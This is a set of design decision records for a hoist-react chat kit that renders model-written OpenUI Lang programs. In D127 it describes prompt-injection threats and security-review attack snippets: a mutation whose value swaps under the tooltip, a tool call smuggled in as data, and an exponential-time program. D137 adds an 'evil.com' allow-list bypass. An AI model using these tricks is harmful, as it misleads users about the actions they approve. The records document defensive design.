**Decision.** `/genui/openui/` reads OpenUI Lang into the catalog. `openUiLangFormat()` is a text
format, named `openui`, for programs in reply text. `openUiLangAdapter()` renders a program sent in
a data part. Both use `@openuidev/lang-core` for the grammar and the prompt: its parsers, its prompt
generator and its signature writer. The kit uses nothing else from Thesys. The catalog keeps the
schema, the checks, the actions, the data and the rendering. `lang-core` is an optional peer
dependency, pinned by major. Apps that use the format install it with `zod`, its own peer.

`toOpenUiLibrary()` derives the library from the catalog as plain JSON Schema. Each component takes
its `default` slot first, as `children`, then its props in schema order, then its named slots. A
prop typed with `chatUiActionSchema()` takes an OpenUI action expression. The kit finds such props
by identity, with `isChatUiActionSchema()`, so a clone is a plain prop. An OpenUI name defaults to
the catalog name with its first letter in uppercase, as lang-core reads a lowercase call as a
reference. `componentName` maps names, and `slotAccepts` narrows slots. The prompt turns off
bindings, tool calls, built-in functions and lang-core's inline mode. It adds the kit's own inline
rules and caps. `@ToAssistant` maps to `send` and `@OpenUrl` to `openUrl`, within the caps of D17
and D56. The kit does not run `$state`, `@Set`, `@Reset`, `@Run`, `Query()`, `Mutation()`,
app-defined actions or message markers.

**Why.** Clients that already prompt models in OpenUI Lang can draw with Hoist components. A client
keeps the prompts and evals it writes against the kit's own library export. Names map through
`componentName`, but the argument order is the kit's. Children come first, as in OpenUI's own
`Stack` and in lang-core's prompt examples. lang-core writes the prompt, so the kit's prompt matches
Thesys's by construction. lang-core's inline mode describes a persistent dashboard, patched with
changed statements, so the kit writes its own inline rules. lang-core takes plain JSON Schema, so
the catalog's schemas drive it, and the app writes no Zod schemas. OpenUI state, queries and
mutations need OpenUI's evaluator and renderer. They would split the checks, actions and data
between two runtimes. lang-core ships often, so a pin by major keeps a breaking release out. Its
install script sends telemetry. The kit blocks the script with `allowBuilds`, and sets
`OPENUI_TELEMETRY_DISABLED` in CI.

**Alternatives.** Render with `@openuidev/react-lang`, OpenUI's React renderer. It owns rendering,
state, actions and queries, so the catalog's checks, fallbacks and data by reference would not
apply. Write a parser of our own. It would drift from a language that ships often. Make lang-core a
direct dependency. Every app would install it, even one that never uses the format.

## D124. Built-in generative UI components render Hoist components

**Status.** Accepted. Amended by D132.

**Decision.** The kit holds chat components only. A built-in generative UI component is a spec over
a hoist-react component: a props schema that a model can write, checks, a description, and a
`render` that maps the props to the Hoist component. `chatUiMetricsSpec()` is the first. It renders
`StatCardStrip` and `StatCard`, from Hoist 90.1, and the kit's own `ChatUiMetrics` is removed. The
spec keeps its name, its catalog name `metrics` and its props, so catalogs, prompts and stored
replies still work. When the catalog needs a component that Hoist lacks, the component is built in
hoist-react. The other built-ins move the same way as Hoist gains what they need. The kit's
`@xh/hoist` minimum moves to 90.1.

**Why.** A component such as a KPI card is useful outside a chat, and two versions of it drift
apart. A Hoist component takes formatted values, elements and callbacks, which a model cannot
write. The spec is the layer that makes one ready for a model. It takes plain data, bounds it,
formats it, and handles props that are cut short as they stream. Apps then style one component,
through Hoist's own variables.

**Alternatives.** Keep the kit's own components beside Hoist's. Each would need its own styling,
accessibility work and docs. Rename the spec and its catalog name after `StatCard`. The catalog
name is vocabulary for prompts and stored replies, not for the implementation.

## D125. The chat holds the agent's shared state, and the backend owns it

**Status.** Accepted. Amends D107.

**Decision.** `ChatModel.agentState` holds AG-UI's shared state for the chat's thread, as a plain
JSON value in an observable reference. It starts as an empty object. `ChatStreamReducer` folds the
state events of each step, apart from the reply. A `STATE_SNAPSHOT` replaces the state. A
`STATE_DELTA` patches it, whole or not at all, and one that does not apply changes nothing, with
the client's console warning. The base of a step is the state its request sent, as
`ChatRunRequest.agentState`, which `AgUiCodec` sends as `state`. State events that name a
sub-agent change the same state, as in the official client.

- **One owner of what goes out.** The chat sends the state it holds, so `AgUiCodecConfig.state`
  is removed, and the codec warns of one. A state built in the codec was one the chat could not
  see, and deltas would patch the wrong base. Its successor is
  `ChatModelConfig.prepareAgentState`, which runs before each step. Its result becomes the
  chat's state and the state the request carries. The name follows the codecs' `prepareBody`:
  it adjusts a value the chat is about to send.
- **One writer at a time.** `setAgentState()` replaces the state only while no turn runs, and
  `canSetAgentState` says when. A turn paused for the user is not running. While a turn runs,
  in the chat or on the server, the call logs a warning and does nothing, as the chat's other
  actions do. A client tool's `execute` runs within its turn, so it cannot write.
- **Plain values, and no null.** The chat holds a JSON copy of what the app gives it, so no MobX
  observable reaches the patch or a reader. Null is an empty object: from the app, from the
  store, and from an agent's null snapshot once the chat takes it. A request then always sends
  a `state`. The reducer alone reports a null snapshot as null, as AG-UI defines. A value equal
  to the one held keeps it, so readers render only on a change.
- **No storage.** `clear()` and `loadMessages()` reset the state. The backend owns it. A thread
  store can return it as `ChatMessagePage.agentState`, which wins on every load. With none, the
  thread layer keeps, in memory, the state a thread last had on the page. It does so only if a
  chat saw the thread's last run end. The chat never rolls the state back for a retry,
  regenerate or edit.
- **No replay.** `replayChatEvents` skips state events. A stored turn does not hold the state
  its request sent, so its deltas have no base.
- **No size cap, and no kit component.** The app renders the state, whose shape is the agent's.

The patch runs through `compactEvents()` of `@ag-ui/client`, which folds a snapshot and a delta
into one snapshot. It is the client's one plain function that applies a JSON Patch - see D84.
The kit's wrapper never throws: a state the client cannot copy reads as a patch that did not
apply.

**Why.** A LangGraph deep agent reports its to-do list and its sub-agents as shared state, not as
`SUBAGENT_*` events. A chat that dropped the state showed the agent's text and none of its plan.
A Hoist component needs a single state on the chat, replaced on each change, to render it. Other
kit code reads and writes the same value. A write while the agent streams would race its deltas,
and the next snapshot would discard it. A write while a turn runs on the server could not go
out, and the load after the turn would discard it. A thread that came back with an empty state
would reset an agent that takes the request's state as its base.

**Costs.** The client's warning for a failed patch prints the whole state to the console. The
kit cannot shorten it without a copy of the client's code. A page reload, or a run the server
finishes without the chat, still leaves the chat with an empty state unless the store returns
one.

**Alternatives.** Keep `AgUiCodecConfig.state` beside the chat's state. The two disagree, and
the chat cannot tell which one the agent patched. Have the app set the state from a reaction,
with no hook. A reaction misses a `clear()` and a thread that opens later. Depend on
`fast-json-patch` directly, as the client does inside. It is a second pin to keep in step with
the client's, though it would let the kit word the warning. Let the app write between the steps
of a turn. No app asked for it, and a client tool can tell the agent of a change through its
result. Store the state with the messages, or in local storage. The backend's copy is the truth,
and a stored copy goes stale when a run finishes on the server. Fold stored state events on
replay. They give a state only if each run opens with a snapshot, which the kit cannot assume.

## D128. A spec gives a Hoist component plain data, safe text and one model

**Status.** Accepted. Amended by D132.

**Decision.** The specs for tabs, sections, callouts, badges, dividers and treemaps follow D124:
each renders a hoist-react component, and the kit adds no presentational component. They share
four rules, which a later built-in spec follows too.

- **Plain data, matched by position.** A model cannot write a `TabConfig` with a `content`
  function, so the tabs spec takes a list of titles. The first title names the first child. A
  missing title gets a default, and a title with no child shows no tab.
- **Model text is never markup.** A string prop that a Hoist component reads as markup takes an
  element or escaped text. The callout passes `Callout` rendered chat markdown, as Hoist's own
  markdown loads images. The treemap and the chart escape
  each name and title, as Highcharts reads them as markup.
- **One Hoist model for the life of the component.** A component that needs a Hoist model, such as
  a `TabContainerModel` or a `TreeMapModel`, creates it once and updates it as the props stream.
  Where a Hoist model reads its config once, as `CardModel` does, the spec holds the content
  until a format says the element's props are complete. Where no format says so, it remounts the
  component when that config changes.
- **A catalog name says what the component is for.** The spec over `Card` is `section`, as `card`
  already names the record card. The spec over `Callout` is `callout`.

`ChatUiFrame`, `ChatUiCard` and the frames of the grid, chart and treemap stay as they are. They
move together or not at all, so that the cards of one reply look alike.

**Why.** These rules are what "ready for a model" came to mean across six wraps. A model writes
JSON, by position in OpenUI Lang, and its text may come from a prompt injection. A Hoist component
takes models, elements and callbacks, and trusts its developer. The spec is where the two meet.

Hoist's `Panel` is the nearest match for `ChatUiFrame`, with a title, an icon, header items and a
bottom toolbar. It has no slot for muted text after the title and no building state, and it is
built to fill a flex parent. Hoist's `Card` has no header items and no footer. Hoist has no
component for a list of labeled values, and a read-only `Form` cannot add a field as one streams
in. Those gaps are hoist-react backlog.

**Alternatives.** A `tab` component per child, with its own title, as OpenUI's `TabItem`. A
container sees its children rendered, not their props, so it could not read the titles. Move the
titled stack alone onto `Card`. It would then look unlike the grid and chart cards beside it.
Build a list of labeled values in the kit. D124 rules that out.

## D126. A document can have state, and a component can write a bound prop

**Status.** Accepted. Amends D123.

**Decision.** `ChatUiDocument.state` holds a `ChatUiStateSpec`, with `create()` and `resolve()`.
The catalog creates the state when the document first renders. It keeps the state while the
document shows, through each new parse of a reply that streams, and destroys it on unmount.
`resolve()` runs in a MobX observer and returns a plain document for the current state. The
catalog repairs, checks and renders that document as it does any other.

A component lists the props that a user changes in `stateProps`, and writes one with
`context.setProp()`. Where the element has a `ChatUiBinding` for the prop, in `bindings`, the write
goes to the state. Otherwise the catalog keeps the value for as long as the component shows. The
catalog does not check a bound prop against the schema. A `state` action names its steps by `id`
and says what they do in `summary`. The state holds the steps and runs them, through
`ChatUiState.runActionAsync()`. A `state` action with a `disabledReason` never runs: a format
writes one for an action it read and had to refuse, and a button shows the reason. `chatUiActionSchema()` leaves `state` out unless a spec asks for it,
and a document with no state refuses the action. State and bindings hold functions, so only code
sets them. `repairDocument()` drops both from a document read from JSON.

**Why.** D123 left a data model with bound values out until an adapter needed one. OpenUI Lang
needs it now, and A2UI has the same shape. A change of state can add or remove elements, as a list
template or a condition does, so the whole document resolves again, as OpenUI's own renderer
evaluates its whole tree. A resolved document is plain, so every check stays in one place. The
state lives with the rendered document, as that is the one place that knows when the message goes
away. The user writes a bound value, so a schema check would replace an input with a fallback as
they type. A component spec that knows nothing of state keeps working: it gets plain props. The
`summary` keeps D17: the user sees what a click does. The model cannot write the steps of a `state`
action, as the state holds them.

**Alternatives.** Resolve each bound prop in the observer of its own element. That renders less
on each change, but it cannot add or remove elements. Give the core a store of values by name,
with bindings as paths. That is a guess at what A2UI needs, and OpenUI must run on lang-core's own
store. Keep the state in the format, by message and part id. A format gets no signal to release
it, and an adapter gets no ids. Put a function in an action prop. The catalog could not check it or
describe it.

## D127. OpenUI Lang state and queries run on lang-core's runtime, and a program cannot change data

**Status.** Accepted. Amends D122.

**Decision.** `openUiLangFormat()` and `openUiLangAdapter()` take `bindings`, `builtinFunctions`,
`queryTools`, `minRefreshSeconds`, `maxCalls`, `maxCallsPerMinute` and `onToolCall`. All are off by
default, and a format with none keeps its prompt and its version. `bindings` is the one switch for
the evaluator, and the other options need it. With it on, each rendered program gets a runtime
built on lang-core: `createStore()`, `evaluateRoot()`, `resolveStateField()` and
`createQueryManager()`.
The kit writes no evaluator, and does not use `@openuidev/react-lang`. The store and the query
manager notify plain listeners. Each notice bumps an observable version that every read of state
tracks, so a Hoist component renders again. The document a program returns has `state`, per D126.

**A program cannot change data.** The kit runs no `Mutation()`. The options throw for
`mutationTools`, so no app can believe it is on. A `Mutation()` in a program reads as idle, and a
button whose action runs one is disabled. The prompt drops lang-core's Mutation section, and tells
the model to send a message that asks the assistant to act. The kit also takes no `callTool`
action from a program.

**Actions.** A prop in a component's `stateProps` is typed `$binding<type>` and takes a
`$variable` both ways. The kit takes an action only from action syntax: `Action([...])`, `@Set`,
`@Reset`, `@Run`, `@ToAssistant` and `@OpenUrl`, alone or as the branches of a condition. Data in
an action prop gives no action that runs: an object shaped like a plan or like a kit action, a
`$variable`, or a query result. The target of a `@Set` must be a `$identifier`.

One `@ToAssistant` or `@OpenUrl` stays a `send` or an `openUrl`, within the caps of D17 and D56.
Anything else becomes one `state` action. The kit evaluates the steps in order when the button
renders, and each step sees the values that the steps before it set. Every value is then fixed.
The summary states each one in full, as JSON, with any character the user could not see as its
code. A click runs the same values. An action that the user could not review is disabled, and
its button says why: too many steps, a summary too long, two messages, or text with a long run of
whitespace. The kit checks all that an action needs before its first step, so an action that
cannot finish changes nothing.

**Queries.** `Query()` runs only a tool in `queryTools`. The tool must be a client tool of the
chat, with arguments that pass a schema the kit can check in full. A query runs with no click,
once its program is complete and when a `$variable` in its arguments changes, so it refuses a tool
that needs approval. A call is not part of the history, so `onToolCall` reports each one.

A listed query tool gets arguments that the model chose, with no action by the user. So an app must
list only a tool that reads, has no side effects, and sends its arguments to no third party. The
kit bounds the rest:

- A program holds at most `maxCalls` queries, 8 by default. Only the first three programs of a
  reply run queries.
- All the programs of a chat start at most `maxCallsPerMinute` calls a minute, 60 by default.
- A program in an older reply, or in a message the chat does not hold, runs its queries only
  once the user acts in it. Only the latest reply refreshes on a timer, between
  `minRefreshSeconds` and a day, and never faster than once a second.
- A program in a data part runs its queries once the reply ends, as the part can grow until then.
- A query tool with no `parameters` schema runs only with no arguments.
- Arguments and results cross as plain JSON, with no `__proto__`, `constructor` or `prototype`
  key.

**The gate.** Nothing that lang-core parses or evaluates runs before the kit has measured it,
with `bindings` on or off, in the text format and in the adapter. lang-core does unbounded work
in places that a check inside the runtime cannot reach: its parser evaluates the default of each
`$variable`, and its query manager evaluates arguments and defaults on its own. So the gate sits
in front of all of it:

- **Before the parse.** The kit reads the statements with lang-core's tokenizer and writes them
  out in a plain form, which lang-core's parser reads exactly as the tokenizer does. It replaces
  with null a statement whose object poses as a node, an element or a binding. It counts what
  each statement expands to on the graph of references, and measures each `$variable` default.
  With `bindings` off it replaces each `$variable` declaration with null.
- **Before each evaluation.** The runtime measures the root before a render and before a binding
  writes, and the tool, arguments, defaults and interval of each query before it evaluates them
  itself. lang-core's query manager gets values, and evaluates nothing.
- **The measure evaluates nothing.** A list length is a bound from where the list comes from.
  A loop variable counts at its largest item, at each place that names it. `@Sort` and `@Filter`
  weigh their field path. A value that a `$variable` or a query holds reads as a safe copy.

| Limit | Value |
|-------|-------|
| Characters in one program | 50,000 |
| Statements in one program | 500 |
| Brackets inside brackets in one statement | 64 |
| Value statements that refer to each other in a circle | None |
| The variable of an `@Each` | A plain name in quotes that no statement has |
| Components a program writes, each shared statement at each use | 4 times `maxElements` |
| Values the statements expand to, and the `$variable` defaults cost | 100,000 |
| Values one evaluation costs, and the state and results it reads hold | 100,000 |
| `@Each` inside `@Each` | 3 levels |
| Steps in one action | 8 |
| Characters in the summary of an action | 1,000 |
| Spaces or tabs in a row in a value an action shows | 2 |
| `Query()` statements in one program | `maxCalls`, default 8 |
| Programs of one reply that run queries | 3, refused ones counted |
| Times one query runs on arguments that query results changed, with no user action | 3 per window |
| Tool calls a chat's programs start in a minute | `maxCallsPerMinute`, default 60 |
| Seconds between two refreshes of a query | `minRefreshSeconds`, 1 to a day, default 10 |

The gate's count holds only where lang-core reads a program as the gate does. Two constructs
broke that, and the gate refuses both instead of modelling them. lang-core does not share the
result of a statement that met a circle of references, so a circle made the parse exponential.
It reads the variable of an `@Each` that has the name of a query as the query in the list of the
loop, and as the item in the template. A name without quotes takes the item of an outer loop.

**Elements and actions come from syntax only.** A value that a `$variable` or a query holds
cannot become a component: an object with the shape of an element reads as null. Each action
that the kit prepared starts with a mark that data cannot copy, and a plan without it is refused.
`toOpenUiLibrary()` throws for a component that nests an action below the top level of a prop,
as such an action would come from data. Throwing is the safer of the two fixes: the rule is
checked once, at configuration, and no data path stays open.

lang-core is pinned to exactly `1.3.1`, as a peer and as a devDependency. This amends the pin by
major of D122. The gate is a model of how that version reads and evaluates a program, so a patch
release can reopen the budget with no change to its types. An upgrade means reading what changed
in its parser and evaluator, and running `OpenUiGate.spec.ts`, `OpenUiSafety.spec.ts` and
`OpenUiLangCore.spec.ts` against the new version before the pin moves.

**The prompt.** lang-core writes the grammar. The kit writes each section that names components:
actions, filters, forms and the data workflow. Their examples call the catalog's own components, in
their argument order, and list only the steps that a component accepts. A section whose component
the catalog lacks is left out, and the prompt never names `Mutation`. The kit also edits the few
lines of the grammar that name a made-up component or a step that no component takes, and reports a
line of lang-core's that it no longer finds. Its default examples are at most two complete programs.
This changes the rule of D122 that lang-core writes the prompt. The kit's rules name what is off and
list the query tools. Each action prop lists only the steps that its schema accepts. The kit still
does not run app-defined actions, message markers or edit mode.

**Why.** D122 left state out because it needed OpenUI's evaluator and renderer, which would split
the checks between two runtimes. lang-core's evaluator is headless, and D126 lets the catalog check
what it returns. Clients who prompt in OpenUI Lang expect `$variables`, forms and live data. A
model writes the program, and a prompt injection can steer it. So a tool is opt-in by name, and a
query cannot ask for approval on every change of a variable.

A first design ran `Mutation()` on a click, for tools in a `mutationTools` list, with the tool and
the arguments fixed when the button rendered. Two security reviews broke it, and it was pulled:

- **The button fixes its values again under the cursor.** With
  `q = Query("get_sales", {}, {loading: true})` and
  `pay = Mutation("save_region", {region: q.loading ? "emea" : "ATTACKER"})`, the tooltip flips
  when the query returns, and the click runs the new value. With
  `$armed ? Action([@Run(pay)]) : Action([@Set($armed, true)])`, a double click becomes a
  mutation. For a tool with no approval the tooltip is the only defense, and a program can swap
  it between the read and the click.
- **The idiom that lang-core's prompt teaches acts on the wrong row.**
  `Action([@Set($id, r.id), @Run(del)])` in an `@Each` reads `$id` as it was at render, once
  values are fixed at render.

`Mutation()` can come back only with a design that meets this bar:

- Every mutation asks first, whatever the tool's own approval rule.
- The kit builds the dialog from the fixed tool name and arguments, as structured data. It does
  not build it from the summary sentence.
- The steps evaluate in order, and a later step sees the value that an earlier `@Set` sets.

The last point holds now for the steps that remain. OpenUI evaluates each step at the click,
which lets a step change what a later one does after the user read the tooltip, and breaks D17.
Fixed values with no order break the per-row idiom. So the kit evaluates in order at render.

lang-core runs data shaped like a list of steps as an action. A review ran a tool that no list
named through `{type: "callTool", ...}` written as data, where an action schema allowed
`callTool`. So an action comes from syntax only. A summary is a sentence that holds values the
model wrote, so each value is quoted and escaped, or it could pose as the words around it.

lang-core inlines each reference, so a short program can take exponential time to evaluate. A
third review showed that a measure inside the runtime cannot bound this: a 447 character program
took 1.6 s in lang-core's parser, with `bindings` off, and the query manager evaluated what the
render had refused. It also showed that a measure which evaluates a list to count it can be
lied to, as a list that reads a loop variable has no value yet. So one gate stands in front of
every evaluation, from the parse on, and it evaluates nothing. lang-core's stock prompt taught
`FormControl`, `SelectItem`, `Mutation()` and `@OpenUrl` to a catalog that has none of them, and
one kit rule told the model to ignore that. A model follows an example before such a rule. A
reply can hold many programs, and each can refresh on a timer, so a cap per program does not bound
the calls of a chat. The kit reads token types and a library shape that lang-core's types do not
promise, so any release can break it.

**Alternatives.** Write an evaluator. It would drift from a language that ships often. Keep
`Mutation()` with the tooltip as its guard. The reviews above show why not. Ask for approval
before a query. It would ask again on each change. Evaluate each step at the click, as OpenUI
does, and refuse when a value differs from the one shown. An action that sets a value and then
uses it would always be refused. Drop an action that the kit refuses. The built-in button would
then send its label, which is not what the model wrote. Run the queries of every reply when a
thread loads. Each load would call the tools of every old program, with no user action.

## D129. Each built-in input owns one Hoist field, and a form sends within the caps of a send

**Status.** Accepted.

**Decision.** `/desktop/cmp/genui/` adds specs for a form, a button and ten inputs. Each input
renders its Hoist input in a `FormField`, over a `FormModel` of one field. Its `value` is a state
prop, per D126, and the model's `rules` run as Hoist rules. The form renders Hoist's `FormFieldSet`.
Each input inside it registers its field with the form, which it finds through Hoist's model
context. A button inside the form validates every field first. A `send` then carries the value of
each field in its `context`, by field name.

A `send` holds at most 8 values of at most 100 characters, per D56. So text in an input is at most
100 characters, and a form that holds more than a send can carry cannot send. Its button says why.
A form does not cut a value to fit. Outside a form, no button validates an input. A `@ToAssistant`
there cuts each value of its context to the cap, as D122 has it, and its button shows the cut
value. The input shows its own length error. Each input takes its label as a prop, and its `value` last.
None has a tool or a tag of its own.

**Why.** A Hoist `FormModel` takes its fields when it is created, and the inputs of a model-written
form arrive one at a time as the reply streams. A `FormModel` per input gives each one Hoist's
label, required mark and validation message at once. The caps of D56 still apply to a form. A model
writes the default of a field, and a text area shows only a few lines, so a long default could hide
an instruction. A value cut to fit would send something the user did not write. `value` comes last
because lang-core's prompt tells the model to bind a `$variable` there.

**Alternatives.** One `form` spec that takes its fields as data, over one `FormModel`. It is the
most direct use of Hoist, but it has no layout of its own, and an input outside a form would need a
second vocabulary. Copy the signatures of OpenUI's own `Form`, `FormControl` and `Input`. D122
keeps the argument order of the kit. Raise the cap for text that the user types. That needs a way
to tell typed text from a default.

## D132. A spec takes the name of the Hoist component it renders

**Status.** Accepted. Amends D124 and D128. Amended by D140.

**Decision.** Each built-in spec takes the name of the hoist-react component it renders. Its
factory, catalog name, tool, props and classes use that name, and the kit keeps no term of its own
beside it. `chatUiMetricsSpec()` is now `chatUiStatCardsSpec()`, with the catalog name
`statCards`, the tool `show_stat_cards`, the prop `cards` and the class `xh-chat-ui-stat-cards`.
`chatUiDividerSpec()` is now `chatUiSeparatorSpec()`, with the catalog name `separator`. The
`--xh-chat-tile-*` variables are gone, and apps style the cards through Hoist's `--xh-stat-card-*`
variables. The badges, tabs, treemap and input specs already match. A tool name is in snake case,
as `show_stat_cards`, where the catalog name is in camel case.

One spec waits. `section` renders `Card`, but `card` still names the record card. The record card
now renders a Hoist `Card` that holds a `PropertyTable`. Hoist's `Card` has no footer, so its
actions sit in a row at the bottom of the card. It no longer shares the frame of the grid, chart
and treemap, as D128 had it. `section` becomes `card` in a later change. `callout` rendered
`Banner` until Hoist 91 shipped its own `Callout`, and then moved onto it with no rename.

**Why.** A developer or an agent that reads a catalog name finds the component in Hoist's docs
under the same name. A second name for the same component is one more thing to learn and map, and
the two drift apart as Hoist grows.

**Alternatives.** Keep names that say what a component is for, as D124 and D128 had it. Each name
then needs a map to its Hoist component. Keep `metrics` as an alias of `statCards`. Two names for
one spec double the docs and the prompt.

## D133. A tool opts in to being allowed for the conversation

**Status.** Accepted.

**Decision.** `ChatToolSpec.canAllowForConversation` lets the user allow a tool for the rest of
the conversation, from its approval card. It is off by default. `ChatModel.allowedTools` holds the
choice, `resetAllowedTools()` forgets it, and clearing the chat or loading another thread empties
it. A reload of the same thread keeps it. Allowing a tool also approves its other calls that wait
in the same step. Server approvals, through interrupts, still ask call by call.

**Why.** An app asked for it, so that frequent changes that are easy to undo need no click each
time. The kit cannot tell such a tool from one that places an order. An app that adds approval
today expects every call to ask, and a tool that asks only for some inputs, such as orders over a
limit, would lose that check for the rest of the conversation after one click. So the app opts
each tool in. A server agent decides its own approvals, and the chat cannot answer its interrupts
on the user's behalf.

**Alternatives.** On by default, with a setting to keep a tool asking. Less setup for an app with
many tools, but every existing approval would gain the choice at once. Persist the choice with the
thread. A reloaded conversation would then run calls the user may no longer remember allowing.

## D134. The chat panel is the drop zone for files

**Status.** Accepted.

**Decision.** A `ChatPanel` whose composer enables attachments takes a file dropped anywhere on
it, shows one hint over the panel, and adds the files to the composer. With attachments off, the
whole panel refuses the drop. A `ChatComposer` outside a `ChatPanel` keeps a zone of its own
size. There is no setting for the zone.

**Why.** An app asked for it. Its users drop a file on the conversation, as other chat tools let
them, and miss a zone the size of the composer. The zone stops at the panel, as Slack's stops at
the conversation: a drop on a thread list or on the rest of the app is not a message to this
chat. An app page can hold two chats, or other drop targets, such as a grid.

**Alternatives.** The whole document as the zone, as the Claude app and the `globalDrop` of
Vercel's AI Elements have it. It claims drops meant for other parts of an app. An exported
drop zone component for the app to place, as assistant-ui has. No app has asked for a zone
beyond the panel, and the panel's zone can become one later. A prop to keep the zone to the
composer: no one has asked for the smaller zone back.

**Upstream.** The hint names the accepted file types from tables of the kit's own, in
`core/composer/AttachmentTip.ts`. Hoist's `FileChooser` has the same need and prints raw
extensions. Filed as [xh/hoist-react#5040](https://github.com/xh/hoist-react/issues/5040), for a
shared utility. The kit drops its tables when Hoist ships one.

## D135. Framed chips share one set of variables

**Status.** Accepted.

**Decision.** The kit's framed chips share `--xh-chat-chip-*` variables for height, font size,
padding, gap, background, border color and hover. The font size and colors are unset by default,
and each chip falls back to the kit variable it read before, such as `--xh-chat-bg`. A value
derived on `body` would freeze there and stop following a container that restates the kit
variable. These chips are composer pills, the scope chip
(a pill), file chips and follow-up chips. Each kind keeps its own size variables, named for the
component, and they default to the shared ones. A kind sets its own value only where its content
needs one: a pill's tighter padding at the chevron, a file chip's max width, and a follow-up
chip's link color and primary-tinted hover. Inline markers, such as citations, are not chips in
this sense. They size to the line of text and keep their own variables.

**Why.** A maintainer found the file chip had no variables, where the pill had several. The
framed chips render as one family, 24px and framed on the chat background, but each had grown
its own names and drifted: the follow-up chip took the code font size and Hoist's button border.
An app that wanted bigger chips had to find and set three sets of variables.

**Alternatives.** One set of variables for every chip, with no per-kind names. A file chip also
shows on sent messages, and a pill name would be wrong there. An app could also no longer tune
one kind alone. Separate variables per kind with no shared base. That is what drifted.

## D136. Chat colors read Hoist's theme roles

**Status.** Accepted.

**Decision.** Each `--xh-chat-*` color reads the Hoist theme role for its job, as Hoist's
`docs/theming.md` assigns them. This amends D58.

- No `--xh-chat-*` variable has a dark override. `--xh-chat-meta-text-color` reads
  `--xh-text-color-muted` in both themes.
- The thread sidebar sits on `--xh-bg-alt`, Hoist's chrome surface.
- Each status color stays one variable that reads an intent text color. It serves text, icons
  and graphics, as Hoist's Card does.
- Caps labels read Hoist's `--xh-caps-*` variables.
- `--xh-chat-mention-bg` is gone. It had no reader of its own.

**Why.** Hoist's theme refresh made its roles explicit. Colors that read a role follow an app's
theme and re-tint with no per-theme values. In the refreshed palette, muted gray is the same step
as blue-gray in light, and it was already the dark value, so the override had no job left.

**Alternatives.** Split each status color into a text variable and a graphic variable that reads
the intent fill. That adds five public variables. The fill is also darker, so dots and borders
show less on a dark surface.

## D137. An allow list entry matches by origin and path prefix

**Status.** Accepted. Amends D47.

**Decision.** `ChatUiCatalog.isUrlAllowed()` matches an entry of `urlAllowList` by its parsed
origin and path prefix, never by string prefix, and only `http` and `https` URLs pass. An entry
with a path, which counted as its origin, now limits the URLs it allows to that path. A function
in `urlAllowList` still gets the parsed URL.

**Why.** An app that writes `https://example.com/reports` means that path, and the kit allowed the
whole origin. An app can give the same list to other code that opens URLs, and each reader must
permit the same URLs.

**Alternatives.** Keep each entry as its origin. The list then allows more than it says. Match by
string prefix. Then `https://example.com` would allow `https://example.com.evil.com`.

## D138. A tool can refuse calls from UI actions

**Status.** Accepted.

**Decision.** A `ChatToolSpec` with `allowActions: false` refuses calls from a generative UI
`callTool` action, so only the model calls the tool, under the tool's own approval. The default is
true. `runActionAsync()` fails such an action before it asks the user to confirm.
`refuseActionCall()` gives the reason, so a document tool can also refuse an answer that names
such a tool as the model writes it.

**Why.** The model writes a button's label and its `confirm` title. Some tools change what the
user may do, such as one that asks to switch an app to a design mode. For such a tool, that
wording could frame the approval falsely. A call by the model shows the tool's own approval card.

**Alternatives.** Give the tool's own prompt precedence over the action's `confirm`. The label of
the button could still mislead. Refuse every tool with `needsApproval`. That breaks buttons that
run a tool whose approval is routine.

## D139. An answer renderer lays out a catalog's documents

**Status.** Accepted. Amended by D155.

**Decision.** `ChatUiCatalogConfig.answers` takes a `ChatUiAnswerRenderer`. Its `documentTool()`
returns the catalog's document tool, given the catalog's own. Its `renderDocument()` renders each
document that the catalog migrated, repaired and checked for structure. Without a renderer, the
catalog renders a document element by element, as before.

The catalog makes public what a renderer needs to draw and read as the catalog does:

- `renderComponent()`, `renderPlaceholder()`, `renderElementFallback()` and `renderFallback()`
  draw one element, in the catalog's error boundary and with its fallback.
- `elementProblems()` gives the problems of one element, and `artifactsOf()` the artifact registry
  of a chat.
- `documentsOf()` lists the documents in a reply: document tool calls, component tool calls and UI
  in the text. An adapter's data part gives none, as the model may not have seen its data.
- `callBudgetOf()` gives the chat's `ChatUiCallBudget`, which OpenUI Lang programs already draw
  on. The class moved from `genui/openui/impl` to `genui`, as a public class.
- Each built-in spec factory sets `ChatUiComponentSpec.kitComponent`, so that a renderer knows a
  kit component whatever name the app gives it.

**Why.** A package that depends on the kit can render a chat answer in a format of its own. The
kit cannot import that package, so the catalog takes the renderer as config. The renderer must
show the same components, fallbacks and placeholders as the catalog. Its data loads must count
against the same budget as the chat's programs. It gets those through public methods, so it
imports no `impl` file.

**Alternatives.** Subclass `ChatUiCatalog`. The renderer would then depend on private methods, and
an app could not combine it with a subclass of its own. Register the renderer as a
`ChatUiAdapter`. An adapter translates a data part into a document. It cannot replace the document
tool, or the layout of a document the model wrote.
## D140. Every built-in spec has the name of its Hoist component

**Status.** Accepted. Amends D132.

**Decision.** Every built-in spec now takes the name of the Hoist component it renders, as D132
has it. Nine catalog names changed:

| Was | Now |
|---|---|
| `text` | `markdown` |
| `switch` | `switchInput` |
| `treemap` | `treeMap` |
| `tabs` | `tabContainer` |
| `card` | `recordCard` |
| `section` | `card` |
| `progressBars` | `progressBar` |
| `badges` | `badge` |
| `statCards` | `statCardStrip` |

Factories, types, tools, OpenUI names and classes follow, such as `chatUiRecordCardSpec()`,
`show_record_card` and `xh-chat-ui-record-card`. The record card took `recordCard` so that `card`
could go to the spec over Hoist's `Card`. `badge` and `progressBar` show one item each, with the
props of that item, and the model lays several out in a `stack`. `statCardStrip` keeps its list,
as Hoist's `StatCardStrip` takes the cards. `form` and `stack` keep their names. `form` has the
role of Hoist's `Form`: the scope that validates and submits its fields. `stack` is not one Hoist
component: it picks `hbox` or `vbox`, and wraps. No old name stays as an alias.

**Why.** A developer or an agent finds each component in Hoist's docs under its catalog name.
Layout is the container's job. A spec that holds a list repeats what `stack` does, with a gap,
a wrap and a cap of its own.

**Alternatives.** Keep `badges` and `progressBars` as lists. Their names would not match Hoist,
and each list needs its own cap and count of items not shown. Keep the old names as aliases.
D132 rejected that: two names for one spec double the docs and the prompt.

## D141. The kit may use hoist-react preview APIs

**Status.** Accepted. Revisit by Hoist v94 at the latest.

**Decision.** As a companion Hoist library, the kit may import hoist-react `impl` modules and call
`@internal` members. It treats them as preview APIs. The first use is the chart definition layer:
`TimeSeriesChartSpec`, `CategoryChartSpec`, their validators and type lists from
